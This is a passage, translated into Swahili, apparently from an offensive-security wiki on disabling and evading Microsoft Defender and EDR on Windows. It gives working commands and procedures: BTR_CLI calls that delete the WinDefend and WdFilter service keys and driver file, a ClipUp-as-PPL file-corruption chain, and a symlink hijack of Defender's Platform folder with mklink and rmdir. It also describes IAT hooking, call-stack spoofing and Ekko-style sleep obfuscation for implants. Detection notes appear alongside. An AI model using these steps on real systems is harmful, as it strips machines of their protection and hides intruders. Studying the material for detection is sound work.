Kiendeshi cha **Kuondoa wakati wa kuwasha** cha Defender ni mfano mzuri unaokinzana na BYOVD ya kawaida. `BTR.sys` ni sehemu halali ya kurekebisha mfumo iliyotiwa saini na Microsoft, isiyo na hitilafu ya uharibifu wa kumbukumbu wala kiolesura cha IOCTL; baada ya kupata ufikiaji wa msimamizi na `SeLoadDriverPrivilege`, mhusika anaweza badala yake kughushi muamala wake binafsi wa kurekebisha mfumo na kupata uwezo wa kufanya shughuli za faili/usajili wa Ring-0 zilizokusudiwa. Hii ni **mbinu ya kuzima AV/EDR baada ya kuathiri mfumo, si ya kupata ufikiaji wa awali au kupandisha marupurupu**, na kiendeshi kinaweza kutolewa kutoka kwenye rasilimali ya `MpEngine.dll` `BOOTTIMETOOL` ya mfumo lengwa wenyewe, badala ya kuleta kiendeshi cha mtu mwingine kinachoweza kuvutia umakini.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Kuweka kiendeshi cha matumizi ya mara moja

Defender kwa kawaida huweka rasilimali kwenye faili la nasibu la `[a-z]{8}.sys` na kusajili huduma ya kernel yenye jina linalofanana. `DriverEntry` husoma thamani ya `Args` ya huduma, hufungua NTFS ADS iliyorejelewa, hufungua usimbaji na kuthibitisha orodha ya vitendo, huandika mrejesho, na hurejesha `0xC0000056` (`STATUS_DELETE_PENDING`) baada ya utekelezaji kufanikiwa ili kiendeshi kijiondoe badala ya kuendelea kukaa kwenye kumbukumbu. Huduma ghushi ina thamani bainifu zifuatazo.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Mtiririko wa `:changelist` una blob moja iliyosimbwa kwa RC4. Miundo iliyochanganuliwa hutumia tena ufunguo usiobadilika wa baiti 256, kwa hivyo usimbaji fiche si kizuizi cha uidhinishaji. Maandishi ya wazi halali yana kichwa cha jumla cha baiti 24 (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC ya kichwa na kitambulisho cha muamala kinachotokana na payload), kikifuatwa na njia ya mrejesho ya UTF-16 iliyokomeshwa kwa null na idadi yoyote ya vipengee. Kila kipengee kina kichwa cha baiti 16 (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) pamoja na data maalum ya kitendo inayoishia kwa **baiti NUL nne hasa**. Kila eneo la kichwa/data hukaguliwa kivyake kwa polinomu ya CRC-32 `0xEDB88320`, hali ya awali `0xFFFFFFFF`, na **bila XOR ya mwisho** (`~CRC32`); hali ya CRC huwekwa upya kwa kila eneo.<sup>[[36]](#references)[[37]](#references)</sup>

Vitambulisho vya vitendo vinavyokubaliwa hufichua primitives hizi za kernel.<sup>[[36]](#references)[[37]](#references)</sup>

| Kitambulisho | Data ya kipengee | Matokeo |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Futa faili, ikijumuisha faili lililofungwa |
| 2 | `[UTF-16 path]` | Ondoa saraka tupu |
| 3 | `[Flags][source][destination]` | Hamisha faili hadi kwenye njia iliyolindwa iliyochaguliwa na mshambulizi; mahali lengwa tupu humaanisha kufuta |
| 4 | `[Flags][key path]` | Futa ufunguo wa sajili kwa kujirudia |
| 5 | `[Flags][key path + "\\" + value]` | Futa thamani ya sajili |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Unda/sasisha thamani ya sajili na uunde njia za ufunguo ambazo hazipo |

Kwa vitendo vya 5 na 6, kitenganishi cha ufunguo/thamani kwenye waya ni **mikwaju miwili ya nyuma mfululizo**; njia iliyopangiliwa kwa kawaida haitagawanywa ipasavyo. Faili la mrejesho kwa kiasi kikubwa huakisi ombi, lakini baiti nne za kwanza za data ya kila kipengee huwa `NTSTATUS` yake ya matokeo. Kwa vitendo vya 1 na 2, ambavyo havina sehemu ya bendera mwanzoni, BTR husogeza njia kwenye baiti nne za mwisho zilizohifadhiwa ili kutoa nafasi kwa hali hiyo.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Mtiririko wa kazi wa `BTR_CLI` na kipindi cha mapema cha kuwasha

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) hutekeleza mnyororo mzima: hutoa `BTR.sys` kutoka Defender ya ndani, huunda `<random>.sys:changelist` na mtiririko wa mrejesho, husawazisha/ hukokotoa checksum/ husimba kwa njia fiche vitendo vilivyounganishwa, huunda moja kwa moja ufunguo wa sajili ya huduma, kisha huita `NtLoadDriver` kwa `-trigger now` au huiacha kama kiendeshi cha kuanza kwa mfumo kwa `-trigger boot`. Uwekaji wa moja kwa moja kwenye sajili huepuka njia ya kawaida ya SCM `CreateServiceW` na kwa hivyo **hau** zalishi ID ya Tukio 7045 ya usakinishaji wa huduma. Vifaa vilivyoanzishwa wakati wa kuwasha vinaweza kuondolewa baadaye kwa kutumia `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` haiwezi kutumika kwa sababu BTR hufanya I/O ya faili kutoka `DriverEntry` kabla safu ya hifadhi na kiungo cha `SystemRoot` havijawa tayari. `Start=1` pamoja na kundi la kipaumbele cha juu la `Boot Bus Extender` badala yake hutekelezwa katika Awamu ya 1: NTFS inaweza kutumika, lakini viendeshi vingi vya usalama vinavyoanza pamoja na mfumo na huduma za EDR za hali ya mtumiaji bado hazijaanzishwa. Vichujio vinavyoanza wakati wa kuwasha kama vile `WdFilter` huenda tayari vimepakiwa, lakini BTR inaweza kuondoa faili zake za programu au usanidi wake wa huduma kabla ya kuwasha kunakofuata, na inaweza kufuta faili za programu za huduma kabla SCM haijazizindua. ELAM haizibi mwanya huu kwa sababu BTR huendeshwa baada ya tathmini ya viendeshi vya kuwasha na ina saini halali ya Microsoft.<sup>[[36]](#references)</sup>

Vitendo vingi hutekelezwa katika muamala mmoja. PoC huweka Action 1 mwanzoni kwa `\SystemRoot\Temp\BootClean.log` iliyowekwa moja kwa moja: BTR huunda kumbukumbu hii, kisha hutekeleza ombi lake la kufuta na kuiondoa kabla ya kujiondoa. Hili hupunguza ushahidi, huku kuweka maoni katika `<random>.sys:<random>.dat` kukiruhusu kuondoa kiendeshi na mitiririko yote miwili kwa pamoja.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Uhusishaji wa ugunduzi wenye ishara thabiti

Sheria zinazotegemea saini pekee na orodha ya Microsoft ya viendeshi dhaifu vilivyozuiwa hazishughulikii matumizi mabaya ya utendaji uliokusudiwa wa BTR. Pendelea uhusishaji huu wa kitabia, huku ukitofautisha asili halali ya Defender na programu yoyote ya uzinduzi.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Uundaji wa `.sys:changelist` ni wa kawaida kwa hatua za maandalizi za BTR. ADS ya `.dat` iliyoambatishwa kwenye `.sys` hiyo hiyo inatia shaka zaidi, kwa sababu kwa kawaida Defender halali huweka maoni chini ya `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 bila System 7045:** husisha uundaji wa moja kwa moja wa `HKLM\SYSTEM\CurrentControlSet\Services\<random>` iliyo na `Args=...:changelist` na `Group=Boot Bus Extender` bila tukio linalolingana la usakinishaji wa SCM.
- **Sysmon 6 -> 23:** husisha upakiaji wa kiendeshi kinachojulikana cha BTR kutoka chanzo kisicho cha Defender na ufutaji wa faili unaofuata unaohusishwa na `System`/PID 4, hasa faili za programu za usalama.
- **Sysmon 11 -> 23:** toa tahadhari kuhusu uundaji na ufutaji wa haraka wa `\SystemRoot\Temp\BootClean.log` unaofanywa na `System`/PID 4.
- Dhibiti na kagua utoaji/uwezeshaji wa `SeLoadDriverPrivilege`; saini ya Microsoft pekee haitoshi kuthibitisha uaminifu pale kiendeshi cha zana ya usalama kinapowekwa na `cmd.exe`, PowerShell, au mchakato usiojulikana.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Kutumia vibaya Protected Process Light (PPL) ili kuingilia AV/EDR kwa kutumia LOLBINs

Protected Process Light (PPL) hutekeleza mfumo wa viwango vya watia saini ili michakato yenye ulinzi wa kiwango sawa au cha juu pekee iweze kuingiliana. Kwa upande wa mashambulizi, ikiwa unaweza kuzindua kihalali programu ya jozi iliyowezeshwa kwa PPL na kudhibiti hoja zake, unaweza kubadili utendaji usio na madhara (k.m., uwekaji kumbukumbu) kuwa njia yenye vizuizi, njia ya kuandika inayotumia PPL dhidi ya saraka zilizolindwa zinazotumiwa na AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Kinachofanya mchakato uendeshwe kama PPL
- EXE lengwa (na DLL zozote zilizopakiwa) lazima zisainiwe kwa EKU inayoweza kutumia PPL.
- Mchakato lazima uundwe kwa CreateProcess kwa kutumia alama hizi: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Kiwango cha ulinzi kinachooana lazima kiombwe na kilingane na mtia saini wa programu jozi (k.m., `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` kwa watia saini wa programu hasidi, `PROTECTION_LEVEL_WINDOWS` kwa watia saini wa Windows). Viwango visivyo sahihi vitasababisha uundaji kushindwa.

Tazama pia utangulizi mpana zaidi wa PP/PPL na ulinzi wa LSASS hapa:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Zana za uzinduzi
- Kisadizi huria: CreateProcessAsPPL (huchagua kiwango cha ulinzi na kupeleka hoja kwa EXE lengwa):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Muundo wa matumizi:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Kipengele cha LOLBIN: ClipUp.exe
- Programu ya mfumo iliyotiwa sahihi `C:\Windows\System32\ClipUp.exe` hujianzisha yenyewe na hukubali kigezo cha kuandika faili ya kumbukumbu kwenye njia iliyobainishwa na mwito.
- Inapozinduliwa kama mchakato wa PPL, uandishi wa faili hufanyika ukiwa umeungwa mkono na PPL.
- ClipUp haiwezi kuchanganua njia zilizo na nafasi; tumia njia fupi za 8.3 kuelekeza kwenye maeneo ambayo kwa kawaida yamelindwa.

Vifaa saidizi vya njia fupi za 8.3
- Orodhesha majina mafupi: tumia `dir /x` katika kila saraka ya mzazi.
- Bainisha njia fupi katika cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Mlolongo wa unyanyasaji (muhtasari)
1) Zindua LOLBIN yenye uwezo wa PPL (ClipUp) kwa kutumia `CREATE_PROTECTED_PROCESS` kupitia kizindua (kwa mfano, CreateProcessAsPPL).
2) Pitisha hoja ya njia ya kumbukumbu ya ClipUp ili kulazimisha uundaji wa faili katika saraka ya AV iliyolindwa (kwa mfano, Defender Platform). Tumia majina mafupi ya 8.3 ikihitajika.
3) Ikiwa faili ya programu lengwa kwa kawaida hufunguliwa/kufungwa na AV inapokuwa inaendeshwa (kwa mfano, MsMpEng.exe), panga uandishi wakati wa kuwasha kompyuta kabla ya AV kuanza kwa kusakinisha huduma ya kujiwasha kiotomatiki inayoanza mapema kwa uhakika. Thibitisha mpangilio wa kuwasha kwa kutumia Process Monitor (ukusanyaji wa kumbukumbu wakati wa kuwasha).
4) Kompyuta inapowashwa upya, uandishi unaoungwa mkono na PPL hufanyika kabla ya AV kufunga faili zake za programu, na hivyo kuharibu faili lengwa na kuzuia kuanza kwake.

Mfano wa amri ya utekelezaji (njia zimefichwa/zimefupishwa kwa usalama):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Maelezo na vikwazo
- Huwezi kudhibiti maudhui ambayo ClipUp huandika isipokuwa mahali yanapoandikwa; kipengele hiki kinafaa kwa kuharibu faili badala ya kuingiza maudhui mahususi kwa usahihi.
- Inahitaji haki za msimamizi wa ndani/SYSTEM ili kusakinisha/kuanzisha huduma na kipindi cha kuwasha upya kompyuta.
- Muda ni muhimu sana: faili lengwa haipaswi kuwa limefunguliwa; utekelezaji wakati wa kuwasha huepusha kufungwa kwa faili.

Ugunduzi
- Uundaji wa mchakato wa `ClipUp.exe` wenye hoja zisizo za kawaida, hasa unapozinduliwa na vizindua visivyo vya kawaida, karibu na wakati wa kuwasha.
- Huduma mpya zilizowekwa kujiwasha kiotomatiki kwa kutumia programu zinazotia shaka na zinazoanza mara kwa mara kabla ya Defender/AV. Chunguza uundaji/urekebishaji wa huduma kabla ya hitilafu za kuwasha Defender.
- Ufuatiliaji wa uadilifu wa faili katika faili za programu za Defender/saraka za Platform; uundaji/urekebishaji usiotarajiwa wa faili unaofanywa na michakato yenye alama za mchakato uliolindwa.
- Data ya telemetry ya ETW/EDR: tafuta michakato iliyoundwa kwa kutumia `CREATE_PROTECTED_PROCESS` na matumizi yasiyo ya kawaida ya kiwango cha PPL na programu zisizo za AV.

Hatua za Kupunguza Hatari
- WDAC/Code Integrity: zuia ni jozi zipi za programu zilizotiwa saini zinaweza kuendeshwa kama PPL na chini ya michakato gani mama; zuia uanzishaji wa ClipUp nje ya miktadha halali.
- Usimamizi wa huduma: zuia uundaji/urekebishaji wa huduma zinazowashwa kiotomatiki na fuatilia udanganyifu wa mpangilio wa uanzishaji.
- Hakikisha ulinzi dhidi ya kuchezewa wa Defender na ulinzi wa uanzishaji wa mapema umewashwa; chunguza hitilafu za uanzishaji zinazoashiria kuharibika kwa programu ya jozi.
- Fikiria kuzima uundaji wa majina mafupi ya 8.3 kwenye viwango vinavyohifadhi zana za usalama ikiwa kunaendana na mazingira yako (jaribu kwa kina).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Kuchezea Microsoft Defender kupitia Utekaji wa Kiungo cha Ishara cha Folda ya Toleo la Jukwaa

Windows Defender huchagua jukwaa itakalotumia kwa kuorodhesha folda ndogo zilizo chini ya:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Huchagua folda ndogo yenye mfuatano wa toleo ulio juu zaidi kialfabeti (kwa mfano, `4.18.25070.5-0`), kisha huwasha michakato ya huduma ya Defender kutoka hapo (na kusasisha njia za huduma/usajili ipasavyo). Uteuzi huu huamini maingizo ya saraka, yakiwemo viunganishi vya kuelekeza upya saraka (viungo vya ishara). Msimamizi anaweza kutumia hili kuelekeza upya Defender kwenye njia inayoweza kuandikwa na mshambuliaji na kufanikisha upakiaji wa DLL kutoka pembeni au kuvuruga huduma.<sup>[[21]](#references)[[22]](#references)</sup>

Masharti ya awali
- Msimamizi wa Ndani (anahitajika kuunda saraka/viungo vya ishara chini ya folda ya Platform)
- Uwezo wa kuwasha upya kompyuta au kuanzisha uteuzi upya wa jukwaa la Defender (huduma huanzishwa upya kompyuta inapowashwa)
- Zana zilizojengewa ndani pekee zinahitajika (mklink)

Kwa nini inafanya kazi
- Defender huzuia uandishi kwenye folda zake yenyewe, lakini uteuzi wake wa jukwaa huamini maingizo ya saraka na kuchagua toleo lililo juu zaidi kialfabeti bila kuthibitisha kuwa lengwa linaelekezwa kwenye njia iliyolindwa/inayoaminika.

Hatua kwa hatua (mfano)
1) Andaa nakala inayoweza kuandikiwa ya folda ya sasa ya jukwaa, kwa mfano `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Unda kiungo cha ishara cha saraka chenye toleo la juu zaidi ndani ya Platform kinachoelekeza kwenye folda yako:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Anzisha uteuzi (kuwasha upya kompyuta kunapendekezwa):
```cmd
shutdown /r /t 0
```
4) Thibitisha kuwa MsMpEng.exe (WinDefend) inaendeshwa kutoka kwenye njia iliyoelekezwa upya:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Unapaswa kuona njia mpya ya mchakato chini ya `C:\TMP\AV\` na usanidi/usajili wa huduma ukionyesha eneo hilo.

Chaguo baada ya unyonyaji
- Kupakia DLL kutoka pembeni/utekelezaji wa msimbo: Weka au badilisha DLL ambazo Defender hupakia kutoka kwenye saraka yake ya programu ili kutekeleza msimbo katika michakato ya Defender. Tazama sehemu iliyo hapo juu: [Kupakia DLL kutoka Pembeni na Uwakilishi](#dll-sideloading--proxying).
- Kusimamisha/kukatiza huduma: Ondoa kiungo cha ishara cha toleo ili wakati wa kuwasha tena, njia iliyosanidiwa isitatue na Defender ishindwe kuwaka:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Kumbuka kuwa mbinu hii yenyewe haitoi ongezeko la mamlaka; inahitaji haki za msimamizi.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Ukamataji wa API/IAT + Ughushi wa Rafu ya Miito kwa PIC (mtindo wa Crystal Kit)

Timu nyekundu zinaweza kuhamishia ukwepaji wa wakati wa utekelezaji kutoka kwenye implant ya C2 hadi kwenye moduli lengwa yenyewe kwa kukamata Jedwali lake la Anwani za Uingizaji (IAT) na kuelekeza API zilizochaguliwa kupitia msimbo huru wa nafasi (PIC) unaodhibitiwa na mshambuliaji. Hii hueneza ukwepaji zaidi ya uso mdogo wa API unaotolewa na vifaa vingi (k.m., CreateProcessA), na kupanua ulinzi huo huo hadi kwa BOF na DLL za baada ya unyonyaji.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Mbinu ya jumla
- Weka blob ya PIC kando ya moduli lengwa kwa kutumia kipakiaji cha kutafakari (iliyotangulizwa au ya ziada). PIC lazima ijitosheleze na iwe huru ya nafasi.
- DLL mwenyeji inapopakiwa, pitia IMAGE_IMPORT_DESCRIPTOR yake na urekebishe maingizo ya IAT ya uingizaji unaolengwa (k.m., CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) yaelekeze kwenye vifungashio vyembamba vya PIC.
- Kila kifungashio cha PIC hutekeleza mbinu za ukwepaji kabla ya kuita API halisi mwishoni. Mbinu za kawaida za ukwepaji ni pamoja na:
  - Kuficha/kufichua kumbukumbu kabla na baada ya mwito (k.m., kusimba maeneo ya beacon, RWX→RX, kubadilisha majina/ruhusa za kurasa) kisha kurejesha hali baada ya mwito.
  - Ughushi wa rafu ya miito: tengeneza rafu isiyo na madhara na uhamie kwenye API lengwa ili uchanganuzi wa rafu ya miito uonyeshe fremu zinazotarajiwa.<sup>[[9]](#references)</sup>
- Kwa uoanifu, toa kiolesura ili hati ya Aggressor (au inayolingana nayo) iweze kusajili API za kukamata kwa Beacon, BOF na DLL za baada ya unyonyaji.

Kwa nini ukamataji wa IAT hapa
- Hufanya kazi kwa msimbo wowote unaotumia uingizaji uliokamatwa, bila kurekebisha msimbo wa zana au kutegemea Beacon kupitisha API mahususi.
- Hushughulikia DLL za baada ya unyonyaji: kukamata LoadLibrary* hukuwezesha kunasa upakiaji wa moduli (k.m., System.Management.Automation.dll, clr.dll) na kutumia mbinu zilezile za kuficha/ukwepaji wa rafu kwa miito yake ya API.
- Hurejesha matumizi ya kuaminika ya amri za baada ya unyonyaji zinazozindua michakato dhidi ya ugunduzi unaotegemea rafu ya miito kwa kufungasha CreateProcessA/W.

Mchoro mdogo wa ukamataji wa IAT (msimbo ghushi wa x64 C/C++)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Vidokezo
- Tekeleza marekebisho baada ya uhamishaji/ASLR na kabla ya matumizi ya kwanza ya uingizaji. Vipakiaji vya kutafakari kama TitanLdr/AceLdr huonyesha ukamataji wakati wa DllMain ya moduli iliyopakiwa.
- Fanya vifungashio viwe vidogo sana na salama kwa PIC; tatua API halisi kupitia thamani ya awali ya IAT uliyonasa kabla ya marekebisho, au kupitia LdrGetProcedureAddress.
- Tumia mabadiliko ya RW → RX kwa PIC na epuka kuacha kurasa zinazoweza kuandikika na kutekelezeka.

Kibanzi cha ughushi wa rafu ya miito
- Vibanzi vya PIC vya mtindo wa Draugr huunda mnyororo ghushi wa miito (anwani za kurejea zilizo ndani ya moduli zisizo na madhara) kisha kuelekeza utekelezaji kwenye API halisi.
- Hii hushinda ugunduzi unaotarajia rafu sanifu kutoka kwa Beacon/BOF zinapoita API nyeti.
- Liunganishe na mbinu za kukata steki/kushona steki ili kufika ndani ya fremu zinazotarajiwa kabla ya utangulizi wa API.

Ujumuishaji wa kiutendaji
- Weka kipakiaji tafakari kabla ya DLL za post‑ex ili PIC na hooks zianze kufanya kazi kiotomatiki DLL inapopakiwa.
- Tumia hati ya Aggressor kusajili API lengwa ili Beacon na BOF zinufaike moja kwa moja na njia ileile ya kukwepa bila mabadiliko ya msimbo.

Mazingatio ya ugunduzi/DFIR
- Uadilifu wa IAT: maingizo yanayoelekezwa kwenye anwani zisizo za picha (heap/anon); uthibitishaji wa mara kwa mara wa viashiria vya uingizaji.
- Hitilafu za steki: anwani za kurudi zisizo katika picha zilizopakiwa; mabadiliko ya ghafla kwenda PIC isiyo ya picha; ukoo usiolingana wa RtlUserThreadStart.
- Taarifa za ufuatiliaji wa kipakiaji: uandikaji ndani ya mchakato kwenye IAT, shughuli za mapema za DllMain zinazorekebisha vijisehemu vya uingizaji, maeneo ya RX yasiyotarajiwa yanayoundwa wakati wa upakiaji.
- Ukwepaji wa upakiaji wa picha: ikiwa unateka LoadLibrary*, fuatilia upakiaji unaotia shaka wa mikusanyiko ya automation/clr unaohusiana na matukio ya kuficha kumbukumbu.

Vipengele vya msingi na mifano inayohusiana
- Vipakiaji tafakari vinavyotekeleza urekebishaji wa IAT wakati wa upakiaji (k.m., TitanLdr, AceLdr)
- Hooks za kuficha kumbukumbu (k.m., simplehook) na PIC ya kukata steki (stackcutting)
- Vijisehemu vya kupotosha steki ya miito ya PIC (k.m., Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Uwekaji wa Hook kwenye IAT Wakati wa Uingizaji + Ufichaji wa Usingizi (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooks za IAT wakati wa uingizaji kupitia PICO inayokaa kwenye kumbukumbu

Ikiwa unadhibiti kipakiaji tafakari, unaweza kuweka hooks kwenye uingizaji **wakati wa** `ProcessImports()` kwa kubadilisha kiashiria cha `GetProcAddress` cha kipakiaji na kitatuzi maalum kinachokagua hooks kwanza:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Unda **PICO inayokaa kwenye kumbukumbu** (kipengee cha PIC endelevu) kinachoendelea kuwepo baada ya PIC ya kipakiaji ya muda kujifuta.
- Hamisha chaguo za kukokotoa za `setup_hooks()` zinazobatilisha kitatuzi cha uingizaji cha kipakiaji (k.m., `funcs.GetProcAddress = _GetProcAddress`).
- Katika `_GetProcAddress`, ruka uingizaji wa ordinal na utumie utafutaji wa hook unaotegemea hash kama `__resolve_hook(ror13hash(name))`. Ikiwa hook ipo, irudishe; vinginevyo, elekeza ombi kwa `GetProcAddress` halisi.
- Sajili vilengwa vya hook wakati wa kuunganisha kwa kutumia maingizo ya Crystal Palace `addhook "MODULE$Func" "hook"`. Hook hubaki halali kwa sababu ipo ndani ya PICO inayokaa kwenye kumbukumbu.

Hii huwezesha **uelekezaji upya wa IAT wakati wa uingizaji** bila kubandika sehemu ya msimbo ya DLL iliyopakiwa baada ya kupakiwa.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Kulazimisha uingizaji unaoweza kuwekwa hook wakati lengwa linatumia kutembea kwenye PEB

Hooks za wakati wa uingizaji huwasha tu ikiwa chaguo la kukokotoa lipo katika IAT ya lengwa. Ikiwa moduli inatatua API kupitia kutembea kwenye PEB + hash (bila ingizo la uingizaji), lazimisha uingizaji halisi ili njia ya `ProcessImports()` ya kipakiaji iione:

- Badilisha utatuzi wa export uliowekwa hash (k.m., `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) na rejeleo la moja kwa moja kama `&WaitForSingleObject`.
- Kompaili hutoa ingizo la IAT, na hivyo kuwezesha uingiliaji wakati kipakiaji rejelezi kinapotatua uingizaji.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Ufichaji wa usingizi/utulivu wa mtindo wa Ekko bila kubandika `Sleep()`

Badala ya kubandika `Sleep`, weka ndoano kwenye **vielelezo halisi vya kusubiri/IPC** vinavyotumiwa na implant (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Kwa kusubiri kwa muda mrefu, funga mwito huo ndani ya msururu wa ufichaji wa mtindo wa Ekko unaosimba kwa njia fiche picha iliyo kwenye kumbukumbu wakati wa kutokuwa na shughuli:<sup>[[31]](#references)[[27]](#references)</sup>

- Tumia `CreateTimerQueueTimer` kuratibu mfululizo wa miito ya kurudi nyuma inayoita `NtContinue` ikiwa na fremu za `CONTEXT` zilizoundwa mahususi.
- Msururu wa kawaida (x64): weka picha kuwa `PAGE_READWRITE` → isimba kwa RC4 kupitia `advapi32!SystemFunction032` kwenye picha nzima iliyopangwa → tekeleza kusubiri kunakozuia → fungua usimbaji wa RC4 → **rejesha ruhusa za kila sehemu** kwa kupitia sehemu za PE → toa ishara ya kukamilika.
- `RtlCaptureContext` hutoa kiolezo cha `CONTEXT`; kitengeneze nakala katika fremu nyingi na uweke rejista (`Rip/Rcx/Rdx/R8/R9`) ili kuita kila hatua.

Maelezo ya kiutendaji: rudisha “mafanikio” kwa kusubiri kwa muda mrefu (kwa mfano, `WAIT_OBJECT_0`) ili mwitaji aendelee huku picha ikiwa imefichwa. Muundo huu huficha moduli dhidi ya vichanganuzi wakati wa vipindi vya kutokuwa na shughuli na huepuka saini ya kawaida ya “`Sleep()` iliyobandikwa”.

Mawazo ya ugunduzi (yanayotegemea telemetry)
- Mifululizo ya ghafla ya miito ya kurudi nyuma ya `CreateTimerQueueTimer` inayoelekeza kwenye `NtContinue`.
- `advapi32!SystemFunction032` kutumiwa kwenye vihifadhi vikubwa vya mfululizo vyenye ukubwa wa picha.
- `VirtualProtect` ya masafa makubwa ikifuatiwa na urejeshaji maalum wa ruhusa kwa kila sehemu.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Usajili wa CFG wakati wa utekelezaji kwa vifaa vya ufichaji wa usingizi

Kwenye mifumo lengwa iliyowezeshwa CFG, mruko wa kwanza usio wa moja kwa moja kuingia kwenye kifaa cha katikati ya chaguo za kukokotoa kama `jmp [rbx]` au `jmp rdi` kwa kawaida utasababisha mchakato kuanguka na `STATUS_STACK_BUFFER_OVERRUN` kwa sababu kifaa hicho hakipo katika metadata ya CFG ya moduli. Ili misururu ya mtindo wa Ekko/Kraken iendelee kufanya kazi ndani ya michakato iliyoimarishwa:<sup>[[30]](#references)</sup>

- Sajili kila lengwa lisilo la moja kwa moja linalotumiwa na msururu kwa `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` na maingizo ya `CFG_CALL_TARGET_VALID`.
- Kwa anwani zilizo ndani ya picha zilizopakiwa (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` lazima ianze kwenye **msingi wa picha** na ijumuishwe **ukubwa wote wa picha**.
- Kwa maeneo yaliyopangwa kwa mikono/PIC/yaliyopondwa, tumia **msingi wa ugawaji** na ukubwa wa ugawaji badala yake.
- Weka alama si tu kwenye kifaa cha usambazaji, bali pia kwenye eksporti zinazofikiwa kwa njia isiyo ya moja kwa moja (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, simu za mfumo za kusubiri/tukio) na sehemu zozote za kutekelezeka zinazodhibitiwa na mshambuliaji ambazo zitakuwa malengo yasiyo ya moja kwa moja.

Hii hubadilisha misururu ya usingizi ya mtindo wa ROP/JOP kutoka “hufanya kazi tu katika michakato isiyo na CFG” na kuwa mbinu inayoweza kutumika tena kwa `explorer.exe`, vivinjari, `svchost.exe` na miisho mingine iliyokusanywa kwa `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Ughushi salama wa CET wa steki kwa nyuzi zinazoingia usingizini

